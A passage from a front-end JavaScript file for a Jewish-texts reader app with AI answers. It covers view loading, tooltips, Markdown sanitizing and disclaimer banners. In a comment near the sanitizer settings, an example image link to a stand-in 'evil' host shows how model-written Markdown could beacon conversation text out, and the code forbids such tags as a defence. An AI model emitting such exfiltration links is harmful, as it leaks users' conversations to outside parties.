/**
 * shell.js -- the app's main script (it used to be an inline <script> at the end of
 * templates/index.html's <body>).
 *
 * Inline, its ~600 KB were most of the page's HTML: fetched and parsed with the
 * markup, in competition with the stylesheets the first paint waits for. As a file
 * it is `defer`red, cached on its own content-hashed URL (backend/module_versions.py
 * asset_url) and no longer part of every HTML response.
 *
 * A classic script, run after parsing and in document order with the other deferred
 * scripts: after the head's (Sentry, marked, DOMPurify, FullCalendar, Clerk), before
 * actions.js (its click listener has to be registered first -- tests/
 * test_inline_handlers.py), the Motion CDN script and the ES modules (main.js ...).
 * Its top-level const/let/function declarations are globals shared with all of them,
 * exactly as they were inline.
 *
 * Nothing here is templated: the icon paths it draws come from
 * window.ShelahIconPaths (written in front of the built file), else the page's
 * <script type="application/json" id="phosphorPaths"> (both from
 * templates/components/icons.html, which knows the icon set).
 */

// SVG path data for the icons this script draws (see the header).
const PHOSPHOR_PATHS = window.ShelahIconPaths || (() => {
    try {
        return JSON.parse(document.getElementById('phosphorPaths')?.textContent || '{}');
    } catch {
        return {};
    }
})();
const phosphorPathMarkup = (name) => `<path d="${PHOSPHOR_PATHS[name] || ''}"/>`;

// "<title> <section>" references are matched with the title as words separated
// by whitespace. Written as `(.+?)\s+<section>` the title and the whitespace after
// it can both take the same run of spaces, and a long run backtracks quadratically.
const REF_TITLE = String.raw`(\S+(?:\s+\S+)*?)`;
const refPattern = (section, flags = '') => new RegExp(String.raw`^${REF_TITLE}\s+${section}$`, flags);
const CHAPTER_REF_RE = refPattern(String.raw`(\d+)(?::\d+)?`);
const INDEX_SECTION_RE = refPattern(String.raw`(\d+[ab]?)`, 'i');
const TALMUD_REF_RE = refPattern(String.raw`(\d+)([ab])(?::(\d+))?`, 'i');
const CHAPTER_RANGE_REF_RE = refPattern(String.raw`(\d+):(\d+)-(\d+):(\d+)`);
const CHAPTER_VERSE_REF_RE = refPattern(String.raw`(\d+)(?::(\d+))?`);
const COMMENTARY_ON_RE = refPattern(String.raw`on\s+(\S.*)`, 'i');
const TRAILING_SECTION_RE = refPattern(String.raw`\d+[a-b]?(?:[:.]\d+[a-b]?)*(?:-\d+(?:[:.]\d+)*)?`, 'i');

// A whitespace run that holds a newline is that newline; any other run is kept.
const newlineIfAny = (run) => (run.includes('\n') ? '\n' : run);

// `text` without the slashes at its end (what /\/+$/ would strip, without its rescans).
function trimTrailingSlashes(text) {
    let end = text.length;
    while (end > 0 && text[end - 1] === '/') end -= 1;
    return text.slice(0, end);
}

// `text` without the whitespace before each comma (what /\s+,/g would strip, without its rescans).
function closeUpCommas(text) {
    return text.split(',').map((piece, i, all) => (i < all.length - 1 ? piece.trimEnd() : piece)).join(',');
}

// Whether `text` holds a "(" with a ")" after at least one character of content.
function hasParenthetical(text) {
    const open = text.indexOf('(');
    return open >= 0 && text.includes(')', open + 2);
}

        // Initial-route gate for hydrateRoute()/hydratePreferences() (see
        // hydrateRoute below). Declared first so both stay callable even if a
        // later top-level statement in this script throws.
        let preferencesHydrated = false;
        let pendingInitialRoute = null;
        // The language on screen, which a link's ?lang= can make differ from
        // the saved one. Declared up here because t() runs long before the
        // language code below is reached. Until the first toggleLanguage, the
        // head script's choice on <html lang>.
        let displayedLanguage = '';
        // Whether the language on screen came from the URL (a one-load
        // override); an entry without ?lang= then restores the saved one.
        let languageFromRoute = false;
        const searchForm = document.getElementById('searchForm');
        const searchInput = /** @type {HTMLInputElement | null} */ (document.getElementById('searchInput'));
        const searchSuggestions = document.getElementById('searchSuggestions');
        const openAiSettingsBtn = document.getElementById('openAiSettingsBtn');
        const bookmarkCurrentBtn = document.getElementById('bookmarkCurrentBtn');
        const semanticBookmarkBtn = document.getElementById('semanticBookmarkBtn');
        const showLeftSidebarTopBtn = document.getElementById('showLeftSidebarTopBtn');
        const settingsMenuBtn = document.getElementById('settingsMenuBtn');
        const settingsPanel = document.getElementById('settingsPanel');
        const settingsMenuContainer = document.getElementById('settingsMenuContainer');
        const themeSegmented = document.getElementById('themeSegmented');
        const brandHomeBtn = document.getElementById('brandHomeBtn');
        const transliterationToggle = /** @type {HTMLInputElement | null} */ (document.getElementById('transliterationToggle'));
        const shulModeToggle = /** @type {HTMLInputElement | null} */ (document.getElementById('shulModeToggle'));
        const shulSubControls = document.getElementById('shulSubControls');
        const shulAutoScrollToggle = /** @type {HTMLInputElement | null} */ (document.getElementById('shulAutoScrollToggle'));
        const shulScrollSpeed = /** @type {HTMLInputElement | null} */ (document.getElementById('shulScrollSpeed'));
        const showVowelsToggle = /** @type {HTMLInputElement | null} */ (document.getElementById('showVowelsToggle'));
        const showCantillationToggle = /** @type {HTMLInputElement | null} */ (document.getElementById('showCantillationToggle'));
        const cantillationToggleRow = document.getElementById('cantillationToggleRow');
        const exportCitationBtn = document.getElementById('exportCitationBtn');
        const exportFormatSelect = /** @type {HTMLSelectElement | null} */ (document.getElementById('exportFormatSelect'));
        const libraryIndexSidebar = document.getElementById('libraryIndexSidebar');
        const libraryIndexModal = document.getElementById('libraryIndexModal');
        const libraryIndexFilterInput = /** @type {HTMLInputElement | null} */ (document.getElementById('libraryIndexFilterInput'));
        const libraryIndexFilterClear = document.getElementById('libraryIndexFilterClear');
        const readerSubtitle = document.getElementById('readerSubtitle');
        const personalShelf = document.getElementById('personalShelf');
        const authControls = document.getElementById('authControls');
        const userProfileMenuContainer = document.getElementById('userProfileMenuContainer');
        const userProfileMenuBtn = document.getElementById('userProfileMenuBtn');
        const userProfileMenu = document.getElementById('userProfileMenu');
        const userProfileMenuLabel = document.getElementById('userProfileMenuLabel');
        const userProfileSignOutAction = document.getElementById('userProfileSignOutAction');
        const userProfileLink = document.getElementById('userProfileLink');
        const signInBtn = document.getElementById('signInBtn');
        const mobileBottomTabs = document.getElementById('mobileBottomTabs');
        const closeLeftSidebarBtn = document.getElementById('closeLeftSidebarBtn');
        const closeRightSidebarBtn = document.getElementById('closeRightSidebarBtn');
        const hideLeftSidebarBtn = document.getElementById('hideLeftSidebarBtn');
        const hideRightSidebarBtn = document.getElementById('hideRightSidebarBtn');
        const mobileDrawerBackdrop = document.getElementById('mobileDrawerBackdrop');
        const leftSidebar = document.getElementById('leftSidebar');
        const rightSidebar = document.getElementById('rightSidebar');

        const readerSettingsBtn = /** @type {HTMLButtonElement | null} */ (document.getElementById('readerSettingsBtn'));
        const readerSettingsBtnLabel = document.getElementById('readerSettingsBtnLabel');
        const readerSettingsPanel = document.getElementById('readerSettingsPanel');
        const readerLayoutSelect = /** @type {HTMLSelectElement | null} */ (document.getElementById('readerLayoutSelect'));
        const readerFontSize = /** @type {HTMLInputElement | null} */ (document.getElementById('readerFontSize'));
        const readerLineHeight = /** @type {HTMLInputElement | null} */ (document.getElementById('readerLineHeight'));
        const shulAutoScrollStatus = document.getElementById('shulAutoScrollStatus');

        const devtoolsInspectorModal = document.getElementById('devtoolsInspectorModal');
        const closeDevtoolsInspectorBtn = document.getElementById('closeDevtoolsInspectorBtn');
        const devtoolsLog = document.getElementById('devtoolsLog');
        const chapterGridModal = /** @type {HTMLDialogElement | null} */ (document.getElementById('chapterGridModal'));
        const chapterGridParashaStrip = document.getElementById('chapterGridParashaStrip');
        const chapterGridItems = document.getElementById('chapterGridItems');
        const chapterGridTitle = document.getElementById('chapterGridTitle');
        const chapterGridSubtitle = document.getElementById('chapterGridSubtitle');
        const closeChapterGridModalBtn = document.getElementById('closeChapterGridModalBtn');
        const readerTopBar = document.getElementById('readerTopBar');
        const readerLibraryTopBarBtn = /** @type {HTMLButtonElement | null} */ (document.getElementById('readerLibraryTopBarBtn'));
        const readerPrevTopBarBtn = document.getElementById('readerPrevTopBarBtn');
        const readerNextTopBarBtn = document.getElementById('readerNextTopBarBtn');
        const readerCommentaryTopBarBtn = document.getElementById('readerCommentaryTopBarBtn');

        const homeGrid = document.getElementById('homeGrid');
        const reader = document.getElementById('reader');
        const mainContainer = document.getElementById('mainContainer');

        // Monotonic request-generation counter for readText(): without this, a
        // slow first selection's response can resolve AFTER a faster second
        // selection's and overwrite its already-rendered content with stale data.
        let _readTextRequestGen = 0;

        // Every loader ends here, in the same task that shows its view: the
        // view-swap flag and the cold-load flag both clear together.
        function finishViewSwap() {
            mainContainer?.classList.remove('is-swapping-view');
            delete document.documentElement.dataset.coldView;
        }

        // ─── Reader loads (audit L-1, L-2) ───────────────────────────────
        // A text, prayer or community load keeps the page: the reader shows
        // at once with its title and verse-shaped rows where the text will be
        // (#readerSkeleton, the same thing a cold load paints first), and the
        // text fades in over them. Nothing covers the page, so the visitor can
        // go elsewhere mid-load (cancelReaderLoad).
        const readerSkeleton = document.getElementById('readerSkeleton');
        // A text renders into #readerSources; a prayer, a community or an
        // error into #readerContent. Both fade in.
        const readerBodies = () => ['readerContent', 'readerSources'].map((id) => document.getElementById(id)).filter(Boolean);
        readerBodies().forEach((el) => el.addEventListener('animationend', (event) => {
            if (event.target === el) el.classList.remove('reader-content-enter');
        }));

        // A change of view (home, a text, a prayer, the history page) runs
        // `swap` -- synchronous: the old view out, the new one's skeleton in --
        // inside a view transition where they're on (motion.js
        // transitionView), else at once. Returns a promise for when the swap
        // has run (a frame later under a transition): a caller that goes on
        // to render into the new view awaits it. `_viewNavDirection` is the
        // way the navigation under way goes: hydrateRoute sets it for Back
        // and Forward (null on the first load: no transition), and every
        // other navigation is forward.
        let _viewNavDirection = 'forward';
        function swapView(swap, { transition = true } = {}) {
            const direction = _viewNavDirection;
            // motion.js not there yet (a click before the module has run) or
            // blocked: no transition to swap inside, so the swap runs at once.
            const motion = transition && direction ? window.ShelahMotion : null;
            const vt = motion?.transitionView
                ? motion.transitionView(swap, { direction })
                : (swap(), null);
            if (!vt) return Promise.resolve();
            vt.updateCallbackDone.catch((err) => window.reportError?.(err));
            return vt.updateCallbackDone.catch(() => {});
        }

        // `toolbar`: a text, whose toolbar (#readerTopBar) keeps or takes its
        // place while it loads, its buttons held back (.is-pending); other
        // views have none. Either way the column's top padding that clears
        // the bar (syncReaderTopBarOffset) settles now, at the click: settled
        // when the content lands, it pushed the skeleton down (CLS 0.1).
        function showReaderSkeleton(title = '', { toolbar = false } = {}) {
            const content = document.getElementById('readerContent');
            // A retry still pending for the view this one replaces is dropped.
            window.ShelahLoadRegion?.abortRegion(content);
            mainContainer?.classList.add('is-swapping-view');
            reader.classList.add('is-loading');
            // The last view's data goes with it: a language switch re-renders
            // a prayer or community still set here (toggleLanguage), over
            // whatever this load shows.
            window.currentPrayerContent = null;
            window.currentCommunityData = null;
            document.getElementById('readerTitle').textContent = title;
            content.innerHTML = '';
            document.getElementById('readerSources').innerHTML = '';
            readerSkeleton?.classList.remove('hidden');
            reader.classList.remove('hidden');
            readerTopBar?.classList.toggle('hidden', !toolbar);
            readerTopBar?.classList.toggle('is-pending', toolbar);
            syncReaderTopBarOffset();
            window.ShelahLoadRegion?.setRegionBusy(reader, true);
            scrollPrimaryToTop('instant');
        }

        // `loaded`: the view arrived, so it fades in where the skeleton stood
        // and "Loaded" is announced. Otherwise it failed (its alert speaks
        // for it) or was called off.
        function hideReaderSkeleton({ loaded = true } = {}) {
            const wasShown = Boolean(readerSkeleton && !readerSkeleton.classList.contains('hidden'));
            readerSkeleton?.classList.add('hidden');
            reader.classList.remove('is-loading');
            readerTopBar?.classList.remove('is-pending');
            window.ShelahLoadRegion?.setRegionBusy(reader, false, { quiet: !loaded });
            if (loaded && wasShown) {
                readerBodies().forEach((el) => {
                    el.classList.remove('reader-content-enter');
                    el.getBoundingClientRect(); // restart it if a load a moment ago started it
                    el.classList.add('reader-content-enter');
                });
            }
            finishViewSwap();
        }

        // Home, the history page or any other view taking over: a reader load
        // still on its way is dropped (its answer, its retries, its skeleton).
        function cancelReaderLoad() {
            _readTextRequestGen += 1;
            window.ShelahLoadRegion?.abortRegion(document.getElementById('readerContent'));
            if (readerSkeleton && !readerSkeleton.classList.contains('hidden')) hideReaderSkeleton({ loaded: false });
        }

        // L-2: a load that first asks the network whether to open a grid
        // (a book's sections, a prayer's parts) shows it on the control that
        // started it, not with an overlay. That control is the one clicked in
        // the last second, else the focused one (Enter in a list). Returns
        // the undo.
        let _lastClickedControl = null;
        let _lastClickedAt = 0;
        document.addEventListener('click', (event) => {
            _lastClickedControl = /** @type {Element} */ (event.target)?.closest?.('button, a, [role="button"], [role="link"], [role="option"], [role="treeitem"]') || null;
            _lastClickedAt = performance.now();
        }, true);
        function markTriggerPending() {
            const clicked = performance.now() - _lastClickedAt < 1000 && _lastClickedControl?.isConnected
                ? _lastClickedControl : null;
            const focused = document.activeElement && document.activeElement !== document.body ? document.activeElement : null;
            const control = clicked || focused;
            if (!control || control.dataset.pending !== undefined) return () => {};
            control.dataset.pending = 'true';
            control.setAttribute('aria-busy', 'true');
            return () => {
                delete control.dataset.pending;
                control.removeAttribute('aria-busy');
            };
        }

        // Data loads give up after 20 s (load-region.js fetchWithin), so a
        // stalled request turns into the region's usual error + retry
        // instead of loading until the page is reloaded.
        function regionFetch(url, init) {
            const within = window.ShelahLoadRegion?.fetchWithin;
            return within ? within(url, init) : fetch(url, init);
        }

        // L-8: a list whose fetch failed. Each of its regions shows the
        // shared alert with Retry; it retries by itself after 2 s and 6 s and
        // when the connection comes back. `reload(attempt)` runs the loader
        // again (a manual Retry starts over at 0), with the region's skeleton
        // back and "Loading…" / "Loaded" on its status line meanwhile.
        const listRegionSkeletons = new WeakMap();
        function failListRegions(regions, message, reload, attempt = 0) {
            const api = window.ShelahLoadRegion;
            const els = regions.filter(Boolean);
            if (!api || !els.length) return;
            els.forEach((el) => {
                if (!listRegionSkeletons.has(el)) listRegionSkeletons.set(el, el.innerHTML);
            });
            const retry = async (next) => {
                els.forEach((el) => {
                    el.innerHTML = listRegionSkeletons.get(el) || '';
                    api.setRegionBusy(el, true);
                });
                await reload(next);
                els.forEach((el) => {
                    if (!el.querySelector('[role="alert"]')) api.setRegionBusy(el, false);
                });
            };
            els.forEach((el) => {
                // A list keeps list children: its alert goes in an <li>.
                const isList = /^(UL|OL)$/.test(el.tagName);
                if (isList) el.textContent = '';
                const host = isList ? el.appendChild(document.createElement('li')) : el;
                api.renderRegionError(host, { message, retry: () => { void retry(0); } });
                el.setAttribute('aria-busy', 'false');
            });
            api.retryLater(els[0], (next) => { void retry(next); }, { attempt });
        }

        // Screens rise into place instead of popping. Whenever one of these
        // goes from hidden to shown -- through any of the many paths that
        // toggle them (readText, goHome, displayPrayer, displayCommunity,
        // ...) -- it replays a short entrance (.view-enter,
        // style.css; transform + opacity only, off under
        // reduced motion). Watching the attributes keeps this in one place.
        // (#readerTopBar already fades up on show via ai.css.)
        // attributeOldValue catches a hide + re-show inside one task (a
        // cached text swapping into an already-open reader) as well.
        function watchViewEntrance(el, enterClass = 'view-enter') {
            if (!el || typeof MutationObserver === 'undefined') return;
            const isShown = () => !el.classList.contains('hidden') && el.style.display !== 'none';
            const wasHidden = (record) => (record.attributeName === 'class'
                ? /(^|\s)hidden(\s|$)/.test(record.oldValue || '')
                : /display:\s*none/.test(record.oldValue || ''));
            let shown = isShown();
            new MutationObserver((records) => {
                const now = isShown();
                // A view transition (swapView) animates this change itself.
                const inTransition = document.documentElement.dataset.vtActive !== undefined;
                if (now && !inTransition && (!shown || records.some(wasHidden))) {
                    el.classList.remove(enterClass);
                    el.getBoundingClientRect(); // restart the animation if it was mid-play
                    el.classList.add(enterClass);
                }
                shown = now;
            }).observe(el, { attributes: true, attributeFilter: ['class', 'style'], attributeOldValue: true });
            el.addEventListener('animationend', (e) => {
                if (e.target === el) el.classList.remove(enterClass);
            });
        }
        watchViewEntrance(homeGrid);
        watchViewEntrance(reader);

        const sidebarContent = document.getElementById('sourcesDynamicContent');
        const selectionInsights = document.getElementById('selectionInsights');
        const selectionInsightsBody = document.getElementById('selectionInsightsBody');
        const selectionInsightsHint = document.getElementById('selectionInsightsHint');
        watchViewEntrance(selectionInsights);

        let infiniteReaderState = {
            loading: false,
            loadingPrev: false,
            nextRef: '',
            prevRef: '',
            // The haftarah ({ ref, heTitle }) that follows the weekly parasha the
            // reader has open; nextRef is that ref until it has been appended.
            haftarah: null,
            seenRefs: new Set(),
            currentVisibleChunkIndex: 0,
            sectionObserver: null,
            // Bumped on every reset, so a previous chapter fetched for one
            // text is never spliced into the next one opened meanwhile.
            generation: 0,
        };

        // When the reader last scrolled and whether a finger is down on it.
        // The previous chapter is spliced in only once both have settled:
        // WebKit drops a scrollTop correction written during a momentum
        // fling, which on phones left the view several verses off.
        const readerScrollActivity = { lastScrollAt: 0, touching: false };
        window.currentTextPayloadChain = [];
        let suggestionFetchSerial = 0;
        let suppressSuggestionMenu = false;

        const APP_PREFS_KEY = "Sh'elahPrefs";
        const APP_SHELF_KEY = "Sh'elahShelf";
        const LANGUAGE_MANUAL_KEY = "Sh'elahLanguageManuallySet";

        const DELAYED_TOOLTIP_SELECTORS = '.chapter-grid-item, .chapter-grid-parasha-link, .chapter-grid-section-items button, .library-node-open, .home-library-link';
        let delayedTooltipTimer = null;
        let delayedTooltipEl = null;

        function getTooltipText(el) {
            if (!el) return '';
            const lang = getCurrentLanguage();
            if (lang && el.dataset[lang]) {
                return String(el.dataset[lang] || '').trim();
            }
            if (el.dataset.tooltip) return String(el.dataset.tooltip || '').trim();
            if (el.dataset.title) return decodeURIComponent(String(el.dataset.title || '').trim());
            if (el.title) return String(el.title || '').trim();
            return '';
        }

        // A mouse-only hint: shown after a beat of real hovering, above the
        // control (below when there is no room), never on touch. A tap sends
        // compatibility mouse events with no pointerType, so the hover is
        // read from pointer events and gated on a fine, hovering pointer.
        const hoverPointer = window.matchMedia?.('(hover: hover) and (pointer: fine)');
        let delayedTooltipTarget = null;

        function showDelayedTooltip(el) {
            const text = getTooltipText(el);
            if (!text || !el.isConnected) return;
            if (!delayedTooltipEl) {
                delayedTooltipEl = document.createElement('div');
                delayedTooltipEl.id = 'delayedTooltip';
                delayedTooltipEl.className = 'delayed-tooltip';
                delayedTooltipEl.setAttribute('role', 'tooltip');
                document.body.appendChild(delayedTooltipEl);
            }
            delayedTooltipEl.textContent = text;
            const rect = el.getBoundingClientRect();
            const tipHeight = delayedTooltipEl.offsetHeight || 32;
            const below = rect.top - tipHeight - 8 < 8;
            const left = Math.min(window.innerWidth - 16, Math.max(16, rect.left + rect.width / 2));
            delayedTooltipEl.classList.toggle('is-below', below);
            delayedTooltipEl.style.left = `${left}px`;
            delayedTooltipEl.style.top = `${below ? rect.bottom : rect.top}px`;
            delayedTooltipEl.classList.add('visible');
        }

        function hideDelayedTooltip() {
            if (delayedTooltipTimer) {
                clearTimeout(delayedTooltipTimer);
                delayedTooltipTimer = null;
            }
            delayedTooltipTarget = null;
            if (delayedTooltipEl) {
                delayedTooltipEl.classList.remove('visible');
            }
        }

        document.addEventListener('pointerover', function (e) {
            if (e.pointerType !== 'mouse' || !e.isTrusted || hoverPointer?.matches === false) return;
            const target = /** @type {Element} */ (e.target).closest?.(DELAYED_TOOLTIP_SELECTORS);
            // Moving between a control's own children is still the same hover.
            if (target === delayedTooltipTarget) return;
            hideDelayedTooltip();
            if (!target || !getTooltipText(target)) return;
            if (target.title && !target.dataset.tooltip) {
                target.dataset.tooltip = target.title;
                target.removeAttribute('title');
            }
            delayedTooltipTarget = target;
            delayedTooltipTimer = setTimeout(() => showDelayedTooltip(target), 1100);
        }, { passive: true });

        document.addEventListener('pointerout', function (e) {
            if (!delayedTooltipTarget) return;
            const related = e.relatedTarget;
            if (related && delayedTooltipTarget.contains(related)) return;
            hideDelayedTooltip();
        }, { passive: true });

        document.addEventListener('scroll', hideDelayedTooltip, { capture: true, passive: true });
        ['pointerdown', 'keydown'].forEach((type) => {
            document.addEventListener(type, hideDelayedTooltip, { passive: true });
        });
        ['blur', 'popstate'].forEach((type) => window.addEventListener(type, hideDelayedTooltip));

        // marked and DOMPurify are not in the page's head: they load through
        // window.ShelahLibs (index.html) the first time an answer is drawn.
        let markedConfigured = false;
        function configureMarked() {
            if (markedConfigured || !window.marked || typeof window.marked.setOptions !== 'function') return;
            markedConfigured = true;
            marked.setOptions({
                gfm: true,
                breaks: true,
                mangle: false,
                headerIds: false,
            });
        }
        configureMarked();

        function answerLibsReady() {
            return Boolean(window.marked && typeof window.marked.parse === 'function'
                && window.DOMPurify && typeof window.DOMPurify.sanitize === 'function');
        }

        let answerLibsLoad = null;
        // Loads marked and DOMPurify (SRI-checked, see index.html). Resolves
        // true when both are usable, false when either is blocked or down.
        function ensureAnswerLibs() {
            if (answerLibsReady()) {
                configureMarked();
                return Promise.resolve(true);
            }
            if (!window.ShelahLibs) return Promise.resolve(false);
            if (!answerLibsLoad) {
                answerLibsLoad = Promise.all([window.ShelahLibs.load('dompurify'), window.ShelahLibs.load('marked')])
                    .then((loaded) => {
                        configureMarked();
                        return loaded.every(Boolean) && answerLibsReady();
                    })
                    .catch(() => false)
                    .finally(() => { answerLibsLoad = null; });
            }
            return answerLibsLoad;
        }

        function normalizeMarkdownSpacing(markdownText) {
            let normalized = String(markdownText || '').replace(/\r\n?/g, '\n');

            // Split inline headers/rules onto their own line before structural spacing enforcement.
            // (A gap of more than 64 whitespace characters is not looked through: it keeps the backtracking bounded.)
            normalized = normalized
                .replace(/([^\n#])\s{0,64}(#{2,6}\s*)/g, '$1\n$2')
                .replace(/(^|\n)(#{2,6})([^\s#])/g, '$1$2 $3')
                .replace(/([^\n])\s{0,64}---\s{0,64}([^\n])/g, '$1\n---\n$2')
                .replace(/([^\n])\s{0,64}---(\n|$)/g, '$1\n---$2')
                .replace(/(^|\n)---\s*([^\n])/g, '$1---\n$2');

            const lines = normalized.split('\n');
            const out = [];

            const trimTrailingBlankLines = () => {
                while (out.length > 0 && out.at(-1) === '') {
                    out.pop();
                }
            };

            lines.forEach((line) => {
                const trimmed = line.trim();
                const isHeader = /^#{2,6}\s+\S/.test(trimmed);
                const isRule = /^---$/.test(trimmed);

                if (isHeader) {
                    trimTrailingBlankLines();
                    if (out.length > 0) {
                        out.push('', '');
                    }
                    out.push(trimmed, '');
                    return;
                }

                if (isRule) {
                    trimTrailingBlankLines();
                    if (out.length > 0) {
                        out.push('');
                    }
                    out.push('---', '');
                    return;
                }

                out.push(line);
            });

            return out.join('\n').replace(/\n{5,}/g, '\n\n\n\n').trim();
        }

        // DOMPurify keeps data-* attributes by default. static/js/actions.js
        // turns data-onclick/-oninput into calls to allowlisted functions, so
        // HTML the model wrote must never be able to carry one (an inline
        // onclick would have been stripped; a data attribute is not). A
        // literal, not window.ShelahActions.ATTRIBUTES: that script loads
        // after this one. tests/test_inline_handlers.py keeps the two equal.
        const ACTION_ATTRIBUTES = ['data-onclick', 'data-onclick-arg', 'data-onclick-encoding', 'data-oninput'];
        // CSP allows img-src https:, so a model-emitted ![](https://evil/?q=...)
        // would beacon conversation text out. Answers are prose; no embeds/forms.
        const ANSWER_FORBIDDEN_TAGS = ['img', 'picture', 'source', 'video', 'audio', 'form', 'input', 'textarea', 'button', 'select', 'style', 'link', 'meta', 'iframe', 'object', 'embed', 'svg', 'math'];

        // Every path that draws an answer waits here first. A failed load
        // still renders, as escaped text (renderAnswerMarkdown below).
        async function renderAnswerMarkdownWhenReady(answerText) {
            await ensureAnswerLibs();
            return renderAnswerMarkdown(answerText);
        }

        function renderAnswerMarkdown(answerText) {
            const raw = normalizeMarkdownSpacing(String(answerText || t('shell.no_synthesis_available')));
            // Markdown is rendered only when the sanitizer loaded too; without
            // DOMPurify (CDN blocked or down) the answer falls through to the
            // escaped plain-text branch, never to unsanitized HTML.
            const canRender = window.marked && typeof window.marked.parse === 'function'
                && window.DOMPurify && typeof window.DOMPurify.sanitize === 'function';
            if (canRender) {
                return DOMPurify.sanitize(marked.parse(raw), { USE_PROFILES: { html: true }, FORBID_ATTR: ACTION_ATTRIBUTES, FORBID_TAGS: ANSWER_FORBIDDEN_TAGS });
            }

            return raw
                .replaceAll('&', '&amp;')
                .replaceAll('<', '&lt;')
                .replaceAll('>', '&gt;')
                .replaceAll('"', '&quot;')
                .replaceAll("'", '&#39;')
                .replaceAll('\n', '<br>');
        }

        // safety_class values that short-circuit synthesis into a referral
        // (backend/claude.py SAFETY_REFERRAL_CLASSES) plus the domain-refusal
        // class -- all of these render the prominent referral variant.
        // "sensitive_intimate" and "ok" stay on the standard variant since
        // they're still answered under AGE_APPROPRIATE_DIRECTIVE, not blocked.
        const SAFETY_REFERRAL_UI_CLASSES = new Set([
            'medical', 'mental_health_or_self_harm', 'abuse_or_minor_safety', 'dangerous_or_illegal',
        ]);

        // Trusted, static icon markup only -- same pattern as
        // _PRIVACY_STATUS_ICONS below (built once at load from the server-rendered path data into
        // raw <path> markup, never combined with dynamic data via innerHTML;
        // the banner's message text is always escaped separately below).
        const _DISCLAIMER_BANNER_ICONS = {
            breaker: phosphorPathMarkup('pause'),
            referral: phosphorPathMarkup('warning'),
            standard: phosphorPathMarkup('book-open'),
        };
        const _DISCLAIMER_BANNER_ROLES = { breaker: 'status', referral: 'alert', standard: 'note' };

        function disclaimerBannerText(kind) {
            if (kind === 'breaker') {
                return t('shell.ai_answers_are_paused_for_today');
            }
            if (kind === 'referral') {
                return t('shell.this_touches_on_safety_or_wellbeing');
            }
            return t('shell.ai_generated_educational_information_not_a');
        }

        // Persistent, non-dismissible disclaimer banner --
        // rendered fresh on every answer so it can never be scrolled-past-once
        // and forgotten, and so referral-class answers get a
        // visually distinct, prominent variant instead of blending into the
        // ordinary answer chrome.
        function renderDisclaimerBanner(bannerEl, safetyClass, breakerTripped) {
            if (!bannerEl) return;
            bannerEl.classList.remove('hidden');
            const isReferral = SAFETY_REFERRAL_UI_CLASSES.has(String(safetyClass || 'ok'));
            // breakerTripped takes precedence over
            // the ordinary referral/note split -- the global cost breaker always
            // reports safety_class "ok" (asgi.py::_ask_async_breaker_paused_payload),
            // so these two states never actually collide in practice, but checking
            // breakerTripped first keeps that true even if that changes later.
            bannerEl.classList.toggle('ai-disclaimer-banner--breaker-paused', !!breakerTripped);
            bannerEl.classList.toggle('ai-disclaimer-banner--referral', isReferral && !breakerTripped);
            let kind = 'standard';
            if (breakerTripped) kind = 'breaker';
            else if (isReferral) kind = 'referral';
            bannerEl.setAttribute('role', _DISCLAIMER_BANNER_ROLES[kind]);
            const iconPath = _DISCLAIMER_BANNER_ICONS[kind];
            const text = disclaimerBannerText(kind);
            bannerEl.innerHTML = `<span class="ai-disclaimer-banner-icon" aria-hidden="true"><svg viewBox="0 0 256 256" fill="currentColor" aria-hidden="true">${iconPath}</svg></span>`
                + `<span class="ai-disclaimer-banner-text">${escapeHtml(text)}</span>`;
        }
        const READER_LAYOUT_MANUAL_KEY = "Sh'elahReaderLayoutManuallySet";
        const PARASHA_CACHE_TTL_MS = 1000 * 60 * 60;
        const POPULAR_TEXTS_CACHE_TTL_MS = 1000 * 60 * 60 * 12;
        // Verse-accurate portion starts ({chapter, verse, name}) from
        // static/js/hebrew-ref.js, which carries Sefaria's boundaries.
        const hebrewRef = window.ShelahHebrewRef;
        const TORAH_PARASHA_BY_BOOK = hebrewRef ? hebrewRef.parashotByBook() : {};

        const CHAPTER_GRID_BOOKS = Object.freeze({
            Genesis: 50,
            Exodus: 40,
            Leviticus: 27,
            Numbers: 36,
            Deuteronomy: 34,
            Joshua: 24,
            Judges: 21,
            'I Samuel': 31,
            'II Samuel': 24,
            'I Kings': 22,
            'II Kings': 25,
            Isaiah: 66,
            Jeremiah: 52,
            Ezekiel: 48,
            Hosea: 14,
            Joel: 4,
            Amos: 9,
            Obadiah: 1,
            Jonah: 4,
            Micah: 7,
            Nahum: 3,
            Habakkuk: 3,
            Zephaniah: 3,
            Haggai: 2,
            Zechariah: 14,
            Malachi: 3,
            Psalms: 150,
            Proverbs: 31,
            Job: 42,
            'Song of Songs': 8,
            Ruth: 4,
            Lamentations: 5,
            Ecclesiastes: 12,
            Esther: 10,
            Daniel: 12,
            Ezra: 10,
            Nehemiah: 13,
            'I Chronicles': 29,
            'II Chronicles': 36,
        });

        const HOME_LIBRARY_CATEGORIES = {
            tanakh: {
                title: 'Tanakh', titleHe: 'תנ״ך',
                sections: [
                    {
                        title: 'Torah', titleHe: 'תורה',
                        items: [
                            { label: 'Genesis', labelHe: 'בראשית', ref: 'Genesis', chapters: 50 },
                            { label: 'Exodus', labelHe: 'שמות', ref: 'Exodus', chapters: 40 },
                            { label: 'Leviticus', labelHe: 'ויקרא', ref: 'Leviticus', chapters: 27 },
                            { label: 'Numbers', labelHe: 'במדבר', ref: 'Numbers', chapters: 36 },
                            { label: 'Deuteronomy', labelHe: 'דברים', ref: 'Deuteronomy', chapters: 34 },
                        ]
                    },
                    {
                        title: "Prophets (Nevi'im)", titleHe: 'נביאים',
                        items: [
                            { label: 'Joshua', labelHe: 'יהושע', ref: 'Joshua', chapters: 24 },
                            { label: 'Judges', labelHe: 'שופטים', ref: 'Judges', chapters: 21 },
                            { label: 'I Samuel', labelHe: 'שמואל א', ref: 'I Samuel', chapters: 31 },
                            { label: 'II Samuel', labelHe: 'שמואל ב', ref: 'II Samuel', chapters: 24 },
                            { label: 'I Kings', labelHe: 'מלכים א', ref: 'I Kings', chapters: 22 },
                            { label: 'II Kings', labelHe: 'מלכים ב', ref: 'II Kings', chapters: 25 },
                            { label: 'Isaiah', labelHe: 'ישעיהו', ref: 'Isaiah', chapters: 66 },
                            { label: 'Jeremiah', labelHe: 'ירמיהו', ref: 'Jeremiah', chapters: 52 },
                            { label: 'Ezekiel', labelHe: 'יחזקאל', ref: 'Ezekiel', chapters: 48 },
                            { label: 'Hosea', labelHe: 'הושע', ref: 'Hosea', chapters: 14 },
                            { label: 'Joel', labelHe: 'יואל', ref: 'Joel', chapters: 4 },
                            { label: 'Amos', labelHe: 'עמוס', ref: 'Amos', chapters: 9 },
